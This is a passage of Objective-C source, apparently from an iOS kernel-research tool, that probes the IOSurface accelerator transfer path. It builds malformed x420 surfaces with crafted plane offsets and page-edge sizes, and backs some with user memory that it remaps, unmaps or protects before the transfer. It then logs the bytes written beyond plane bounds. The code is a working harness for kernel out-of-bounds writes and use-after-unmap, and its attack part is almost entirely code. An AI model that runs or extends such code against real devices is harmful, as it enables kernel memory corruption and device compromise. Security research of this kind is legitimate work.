                { "w64_h16_b128",  64,  16, 128,  1024, 16384,  512, 32768, NO,  0 },
                { "w66_h16_b68",   66,  16,  68,  1088, 16384,  544, 32768, NO,  0 },
                { "uptr_unmap_ro",128, 128, 128, 16384, 24576, 8192, 49152, YES, 1 },
                { "uptr_unmap_lk",128, 128, 128, 16384, 24576, 8192, 49152, YES, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", weCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                kern_return_t remapKr = KERN_SUCCESS;
                kern_return_t protKr = KERN_SUCCESS;
                kern_return_t deallocKr = KERN_SUCCESS;
                BOOL uPtrUnmapped = NO;
                if (weCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, weCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, weCases[ci].allocSz);
                        vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
                        remapKr = vm_remap(mach_task_self(), &aliasPtr, weCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                           mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                        if (remapKr != KERN_SUCCESS) {
                            aliasPtr = 0;
                        } else if (weCases[ci].aliasMode == 1) {
                            protKr = vm_protect(mach_task_self(), aliasPtr + 32768, 16384, FALSE, VM_PROT_READ);
                        }
                    }
                }
                NSMutableDictionary *weProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(weCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(weCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(weCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(weCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(weCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(weCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(weCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(weCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(weCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(weCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(weCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(weCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    weProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef weSurf = IOSurfaceCreate((__bridge CFDictionaryRef)weProps);
                if (weSurf) {
                    size_t weSz = IOSurfaceGetAllocSize(weSurf);
                    size_t wePl = IOSurfaceGetPlaneCount(weSurf);
                    uintptr_t surfBaseAddr = 0;
                    if (IOSurfaceLock(weSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(weSurf);
                        surfBaseAddr = (uintptr_t)wb;
                        if (wb && weSz > 0) memset(wb, 0x11, weSz);
                        IOSurfaceUnlock(weSurf, 0, NULL);
                    }
                    if (uPtr && aliasPtr) {
                        deallocKr = vm_deallocate(mach_task_self(), uPtr, weCases[ci].allocSz);
                        if (deallocKr == KERN_SUCCESS) uPtrUnmapped = YES;
                    }
                    kern_return_t weKr = (kern_return_t)0xe00002c7;
                    @try { weKr = fTransfer(accel, liveSurf, weSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; weKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (uPtrUnmapped) {
                        if (aliasPtr) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:weCases[ci].allocSz];
                            for (size_t ti = weCases[ci].p0Sz; ti < weCases[ci].p0Sz + 16 && ti < weCases[ci].allocSz; ti++) {
                                [p0Tail appendFormat:@"%02x", ab[ti]];
                            }
                            size_t p1End = weCases[ci].p1Off + weCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < weCases[ci].allocSz; ti++) {
                                [p1Tail appendFormat:@"%02x", ab[ti]];
                            }
                            size_t alPg2Nz = 0;
                            for (size_t i = 32768; i < weCases[ci].allocSz; i++) {
                                if (ab[i] != 0x11) alPg2Nz++;
                            }
                            [extra appendFormat:@" rm=0x%x pr=0x%x de=0x%x eq=%d alPg2=%zu(b0=%02x%02x%02x%02x)",
                             (unsigned)remapKr, (unsigned)protKr, (unsigned)deallocKr, (surfBaseAddr == (uintptr_t)uPtr) ? 1 : 0,
                             alPg2Nz, ab[32768], ab[32769], ab[32770], ab[32771]];
                        }
                        if (weCases[ci].aliasMode == 2) {
                            vm_size_t regSz = 0;
                            vm_address_t regAddr = (vm_address_t)uPtr;
                            vm_region_basic_info_data_64_t rInfo = {0};
                            mach_msg_type_number_t rCnt = VM_REGION_BASIC_INFO_COUNT_64;
                            mach_port_t objName = MACH_PORT_NULL;
                            kern_return_t regKr = vm_region_64(mach_task_self(), &regAddr, &regSz, VM_REGION_BASIC_INFO_64,
                                                               (vm_region_info_t)&rInfo, &rCnt, &objName);
                            if (objName != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), objName);
                            kern_return_t lkPost = IOSurfaceLock(weSurf, kIOSurfaceLockReadOnly, NULL);
                            uintptr_t basePost = 0;
                            if (lkPost == KERN_SUCCESS) {
                                basePost = (uintptr_t)IOSurfaceGetBaseAddress(weSurf);
                                IOSurfaceUnlock(weSurf, kIOSurfaceLockReadOnly, NULL);
                            }
                            [extra appendFormat:@" reg=(0x%x,a=0x%llx) lkPost=0x%x basePostEq=%d",
                             (unsigned)regKr, (unsigned long long)regAddr, (unsigned)lkPost, (basePost == surfBaseAddr) ? 1 : 0];
                        }
                    } else {
                        if (IOSurfaceLock(weSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(weSurf);
                            if (wb && weSz > 0) {
                                runs = [self modifiedRunsInBuffer:wb length:weSz];
                                for (size_t ti = weCases[ci].p0Sz; ti < weCases[ci].p0Sz + 16 && ti < weSz; ti++) {
                                    [p0Tail appendFormat:@"%02x", wb[ti]];
                                }
                                size_t p1End = weCases[ci].p1Off + weCases[ci].p1Sz;
                                for (size_t ti = p1End; ti < p1End + 16 && ti < weSz; ti++) {
                                    [p1Tail appendFormat:@"%02x", wb[ti]];
                                }
                            }
                            IOSurfaceUnlock(weSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                    }
                    NSString *weLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        weCases[ci].tag, weSz, wePl, (unsigned)weKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:weLine];
                    [report appendFormat:@"%@\n", weLine];
                    CFRelease(weSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x)", weCases[ci].tag, (unsigned)remapKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, weCases[ci].allocSz);
                if (uPtr && !uPtrUnmapped) vm_deallocate(mach_task_self(), uPtr, weCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthFloorAndAliasSource) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                int aliasMode; // 0=none, 1=uPtr as src unmapped before xfer, 2=uPtr dst unmap + VA/region recheck
            } wfCases[6] = {
                { "w32_h16_b64",     32,  16,  64,  1024, 16384,   512, 32768, NO,  0 },
                { "w48_h16_b96",     48,  16,  96,  1536, 16384,   768, 32768, NO,  0 },
                { "w60_h16_b120",    60,  16, 120,  1920, 16384,   960, 32768, NO,  0 },
                { "w64_h16_b128",    64,  16, 128,  2048, 16384,  1024, 32768, NO,  0 },
                { "uptr_src_unmap", 128, 128, 128, 16384, 24576,  8192, 49152, YES, 1 },
                { "uptr_al_recheck",128, 128, 128, 16384, 24576,  8192, 49152, YES, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", wfCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                kern_return_t remapKr = KERN_SUCCESS;
                kern_return_t deallocKr = KERN_SUCCESS;
                BOOL uPtrUnmapped = NO;
                if (wfCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, wfCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, (wfCases[ci].aliasMode == 1) ? 0x5a : 0x11, wfCases[ci].allocSz);
                        vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
                        remapKr = vm_remap(mach_task_self(), &aliasPtr, wfCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                           mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                        if (remapKr != KERN_SUCCESS) aliasPtr = 0;
                    }
                }
                NSMutableDictionary *wfProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(wfCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(wfCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(wfCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wfCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(wfCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wfCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(wfCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wfCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(wfCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wfCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wfCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wfCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    wfProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef wfSurf = IOSurfaceCreate((__bridge CFDictionaryRef)wfProps);
                if (wfSurf) {
                    size_t wfSz = IOSurfaceGetAllocSize(wfSurf);
                    size_t wfPl = IOSurfaceGetPlaneCount(wfSurf);
                    uintptr_t surfBaseAddr = 0;
                    if (IOSurfaceLock(wfSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(wfSurf);
                        surfBaseAddr = (uintptr_t)wb;
                        if (wb && wfSz > 0) memset(wb, (wfCases[ci].aliasMode == 1) ? 0x5a : 0x11, wfSz);
                        IOSurfaceUnlock(wfSurf, 0, NULL);
                    }
                    if (uPtr && aliasPtr) {
                        deallocKr = vm_deallocate(mach_task_self(), uPtr, wfCases[ci].allocSz);
                        if (deallocKr == KERN_SUCCESS) uPtrUnmapped = YES;
                    }
                    IOSurfaceRef auxDst = NULL;
                    if (wfCases[ci].aliasMode == 1) {
                        NSDictionary *auxProps = @{
                            (__bridge NSString *)kIOSurfaceWidth: @(128),
                            (__bridge NSString *)kIOSurfaceHeight: @(128),
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                            (__bridge NSString *)kIOSurfaceAllocSize: @(49152),
                            (__bridge NSString *)kIOSurfacePlaneInfo: @[
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @16384 },
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @24576, (__bridge NSString *)kIOSurfacePlaneSize: @8192 }
                            ]
                        };
                        auxDst = IOSurfaceCreate((__bridge CFDictionaryRef)auxProps);
                        if (auxDst && IOSurfaceLock(auxDst, 0, NULL) == KERN_SUCCESS) {
                            void *ab = IOSurfaceGetBaseAddress(auxDst);
                            size_t asz = IOSurfaceGetAllocSize(auxDst);
                            if (ab && asz > 0) memset(ab, 0x11, asz);
                            IOSurfaceUnlock(auxDst, 0, NULL);
                        }
                    }
                    kern_return_t wfKr = (kern_return_t)0xe00002c7;
                    @try {
                        if (wfCases[ci].aliasMode == 1 && auxDst) {
                            wfKr = fTransfer(accel, wfSurf, auxDst, NULL, NULL, NULL, NULL);
                        } else {
                            wfKr = fTransfer(accel, liveSurf, wfSurf, NULL, NULL, NULL, NULL);
                        }
                    }
                    @catch (NSException *ex) { (void)ex; wfKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (wfCases[ci].aliasMode == 1 && auxDst) {
                        size_t aSz = IOSurfaceGetAllocSize(auxDst);
                        if (IOSurfaceLock(auxDst, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(auxDst);
                            if (ab && aSz > 0) {
                                runs = [self modifiedRunsInBuffer:ab length:aSz];
                                for (size_t ti = 16384; ti < 16384 + 16 && ti < aSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                                for (size_t ti = 32768; ti < 32768 + 16 && ti < aSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            }
                            IOSurfaceUnlock(auxDst, kIOSurfaceLockReadOnly, NULL);
                        }
                        [extra appendFormat:@" rm=0x%x de=0x%x u=0x%llx al=0x%llx", (unsigned)remapKr, (unsigned)deallocKr, (unsigned long long)uPtr, (unsigned long long)aliasPtr];
                    } else if (uPtrUnmapped && aliasPtr) {
                        const uint8_t *ab = (const uint8_t *)aliasPtr;
                        runs = [self modifiedRunsInBuffer:ab length:wfCases[ci].allocSz];
                        for (size_t ti = wfCases[ci].p0Sz; ti < wfCases[ci].p0Sz + 16 && ti < wfCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                        size_t p1End = wfCases[ci].p1Off + wfCases[ci].p1Sz;
                        for (size_t ti = p1End; ti < p1End + 16 && ti < wfCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                        vm_size_t regSz = 0;
                        vm_address_t regAddr = (vm_address_t)uPtr;
                        vm_region_basic_info_data_64_t rInfo = {0};
                        mach_msg_type_number_t rCnt = VM_REGION_BASIC_INFO_COUNT_64;
                        mach_port_t objName = MACH_PORT_NULL;
                        kern_return_t regKr = vm_region_64(mach_task_self(), &regAddr, &regSz, VM_REGION_BASIC_INFO_64,
                                                           (vm_region_info_t)&rInfo, &rCnt, &objName);
                        if (objName != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), objName);
                        kern_return_t lkPost = IOSurfaceLock(wfSurf, kIOSurfaceLockReadOnly, NULL);
                        uintptr_t basePost = 0;
                        uint8_t postB0 = 0, postB32k = 0;
                        kern_return_t pbRd0 = KERN_INVALID_ADDRESS, pbRd32k = KERN_INVALID_ADDRESS;
                        kern_return_t pbRegKr = KERN_INVALID_ADDRESS;
                        vm_address_t pbRegAddr = 0;
                        vm_size_t pbRegSz = 0;
                        if (lkPost == KERN_SUCCESS) {
                            basePost = (uintptr_t)IOSurfaceGetBaseAddress(wfSurf);
                            if (basePost) {
                                vm_size_t got0 = 0, got32k = 0;
                                pbRd0 = vm_read_overwrite(mach_task_self(), (vm_address_t)basePost, 1, (vm_address_t)&postB0, &got0);
                                pbRd32k = vm_read_overwrite(mach_task_self(), (vm_address_t)(basePost + 32768), 1, (vm_address_t)&postB32k, &got32k);
                                pbRegAddr = (vm_address_t)basePost;
                                vm_region_basic_info_data_64_t pbRInfo = {0};
                                mach_msg_type_number_t pbRCnt = VM_REGION_BASIC_INFO_COUNT_64;
                                mach_port_t pbObj = MACH_PORT_NULL;
                                pbRegKr = vm_region_64(mach_task_self(), &pbRegAddr, &pbRegSz, VM_REGION_BASIC_INFO_64,
                                                       (vm_region_info_t)&pbRInfo, &pbRCnt, &pbObj);
                                if (pbObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pbObj);
                            }
                            IOSurfaceUnlock(wfSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                        [extra appendFormat:@" rm=0x%x de=0x%x u=0x%llx al=0x%llx pre=0x%llx post=0x%llx reg=(0x%x,a=0x%llx,sz=0x%llx) lk=0x%x pbRd=(0x%x,0x%x) pbReg=(0x%x,a=0x%llx,sz=0x%llx) pb=(%02x,%02x)",
                         (unsigned)remapKr, (unsigned)deallocKr, (unsigned long long)uPtr, (unsigned long long)aliasPtr,
                         (unsigned long long)surfBaseAddr, (unsigned long long)basePost,
                         (unsigned)regKr, (unsigned long long)regAddr, (unsigned long long)regSz,
                         (unsigned)lkPost, (unsigned)pbRd0, (unsigned)pbRd32k,
                         (unsigned)pbRegKr, (unsigned long long)pbRegAddr, (unsigned long long)pbRegSz,
                         postB0, postB32k];
                    } else {
                        if (IOSurfaceLock(wfSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(wfSurf);
                            if (wb && wfSz > 0) {
                                runs = [self modifiedRunsInBuffer:wb length:wfSz];
                                for (size_t ti = wfCases[ci].p0Sz; ti < wfCases[ci].p0Sz + 16 && ti < wfSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                                size_t p1End = wfCases[ci].p1Off + wfCases[ci].p1Sz;
                                for (size_t ti = p1End; ti < p1End + 16 && ti < wfSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                            }
                            IOSurfaceUnlock(wfSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                    }
                    NSString *wfLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        wfCases[ci].tag, wfSz, wfPl, (unsigned)wfKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:wfLine];
                    [report appendFormat:@"%@\n", wfLine];
                    if (auxDst) CFRelease(auxDst);
                    CFRelease(wfSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x)", wfCases[ci].tag, (unsigned)remapKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, wfCases[ci].allocSz);
                if (uPtr && !uPtrUnmapped) vm_deallocate(mach_task_self(), uPtr, wfCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_AliasBoundary) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                int vaCase; // 0=normal, 1=fixed-VA reuse after unmap, 2=VM_PROT_NONE on page2
            } abCases[6] = {
                { "w16_h16_b64",     16,  16,  64,  1024, 16384,   512, 32768, 0 },
                { "w32_h16_b32",     32,  16,  32,   512, 16384,   256, 32768, 0 },
                { "w64_h16_b64",     64,  16,  64,  1024, 16384,   512, 32768, 0 },
                { "w64_h16_b128_p0", 64,  16, 128,  2048, 16384,  1024, 32768, 0 },
                { "uptr_va_reuse",  128, 128, 128, 16384, 24576,  8192, 49152, 1 },
                { "uptr_none_pg2",  128, 128, 128, 16384, 24576,  8192, 49152, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", abCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                vm_address_t reusePtr = 0;
                kern_return_t remapKr = KERN_SUCCESS, deallocKr = KERN_SUCCESS, reuseKr = KERN_FAILURE, protKr = KERN_SUCCESS;
                BOOL uPtrUnmapped = NO;
                if (abCases[ci].vaCase != 0) {
                    if (vm_allocate(mach_task_self(), &uPtr, abCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, abCases[ci].allocSz);
                        vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
                        remapKr = vm_remap(mach_task_self(), &aliasPtr, abCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                           mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                        if (remapKr != KERN_SUCCESS) aliasPtr = 0;
                    }
                }
                NSMutableDictionary *abProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(abCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(abCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(abCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(abCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(abCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(abCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(abCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(abCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(abCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(abCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(abCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(abCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) abProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                IOSurfaceRef abSurf = IOSurfaceCreate((__bridge CFDictionaryRef)abProps);
                if (abSurf) {
                    size_t abSz = IOSurfaceGetAllocSize(abSurf);
                    size_t abPl = IOSurfaceGetPlaneCount(abSurf);
                    if (IOSurfaceLock(abSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(abSurf);
                        if (wb && abSz > 0) memset(wb, 0x11, abSz);
                        IOSurfaceUnlock(abSurf, 0, NULL);
                    }
                    if (abCases[ci].vaCase == 1 && uPtr && aliasPtr) {
                        deallocKr = vm_deallocate(mach_task_self(), uPtr, abCases[ci].allocSz);
                        if (deallocKr == KERN_SUCCESS) {
                            uPtrUnmapped = YES;
                            reusePtr = uPtr;
                            reuseKr = vm_allocate(mach_task_self(), &reusePtr, abCases[ci].allocSz, VM_FLAGS_FIXED);
                            if (reuseKr == KERN_SUCCESS && reusePtr) {
                                memset((void *)reusePtr, 0x22, abCases[ci].allocSz);
                            } else {
                                reusePtr = 0;
                            }
                        }
                    } else if (abCases[ci].vaCase == 2 && uPtr) {
                        protKr = vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t abKr = (kern_return_t)0xe00002c7;
                    @try { abKr = fTransfer(accel, liveSurf, abSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; abKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (abCases[ci].vaCase != 0 && aliasPtr) {
                        const uint8_t *ab = (const uint8_t *)aliasPtr;
                        runs = [self modifiedRunsInBuffer:ab length:abCases[ci].allocSz];
                        for (size_t ti = abCases[ci].p0Sz; ti < abCases[ci].p0Sz + 16 && ti < abCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                        size_t p1End = abCases[ci].p1Off + abCases[ci].p1Sz;
                        for (size_t ti = p1End; ti < p1End + 16 && ti < abCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                        if (abCases[ci].vaCase == 1) {
                            uint8_t r0 = 0, r32k = 0;
                            if (reusePtr) {
                                vm_size_t g0 = 0, g32k = 0;
                                vm_read_overwrite(mach_task_self(), reusePtr, 1, (vm_address_t)&r0, &g0);
                                vm_read_overwrite(mach_task_self(), reusePtr + 32768, 1, (vm_address_t)&r32k, &g32k);
                            }
                            [extra appendFormat:@" rm=0x%x de=0x%x ru=(0x%x,0x%llx,%02x,%02x)",
                             (unsigned)remapKr, (unsigned)deallocKr, (unsigned)reuseKr, (unsigned long long)reusePtr, r0, r32k];
                        } else {
                            [extra appendFormat:@" rm=0x%x prot=0x%x alPg2=%02x", (unsigned)remapKr, (unsigned)protKr, ab[32768]];
                        }
                    } else if (IOSurfaceLock(abSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(abSurf);
                        if (wb && abSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:abSz];
                            for (size_t ti = abCases[ci].p0Sz; ti < abCases[ci].p0Sz + 16 && ti < abSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = abCases[ci].p1Off + abCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < abSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(abSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *abLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        abCases[ci].tag, abSz, abPl, (unsigned)abKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:abLine];
                    [report appendFormat:@"%@\n", abLine];
                    CFRelease(abSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x)", abCases[ci].tag, (unsigned)remapKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (reusePtr) vm_deallocate(mach_task_self(), reusePtr, abCases[ci].allocSz);
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, abCases[ci].allocSz);
                if (uPtr && !uPtrUnmapped) vm_deallocate(mach_task_self(), uPtr, abCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_PageEdgeAndAliasProt ||
                   self.mode == KPRebootIsolationModeAutoX420_PageEndGuard) {
            struct KPPageEdgeCase {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                int protMode; // 0=none, 1=dst VM_PROT_NONE full allocSz, 2=src VM_PROT_NONE full allocSz
            };
            static const struct KPPageEdgeCase peSafeCases[4] = {
                { "w16_h16_b32",    16,  16,  32,   512, 16384,   256, 32768, 0 },
                { "w24_h16_b48",    24,  16,  48,   768, 16384,   384, 32768, 0 },
                { "uptr_none_all", 128, 128, 128, 16384, 24576,  8192, 49152, 1 },
                { "uptr_src_none", 128, 128, 128, 16384, 24576,  8192, 49152, 2 }
            };
            static const struct KPPageEdgeCase peGuardCases[2] = {
                { "w32_h16_p1end",  32,  16,  32,   512, 16128,   256, 16384, 0 },
                { "w64_h16_p1end",  64,  16,  64,  1024, 15872,   512, 16384, 0 }
            };
            const BOOL isGuardMode = (self.mode == KPRebootIsolationModeAutoX420_PageEndGuard);
            const struct KPPageEdgeCase *peCases = isGuardMode ? peGuardCases : peSafeCases;
            const size_t peCount = isGuardMode ? 2 : 4;
            for (size_t ci = 0; ci < peCount; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", peCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                kern_return_t remapKr = KERN_SUCCESS;
                kern_return_t protKr = KERN_SUCCESS;
                if (peCases[ci].protMode != 0) {
                    if (vm_allocate(mach_task_self(), &uPtr, peCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, (peCases[ci].protMode == 2) ? 0x5a : 0x11, peCases[ci].allocSz);
                        vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
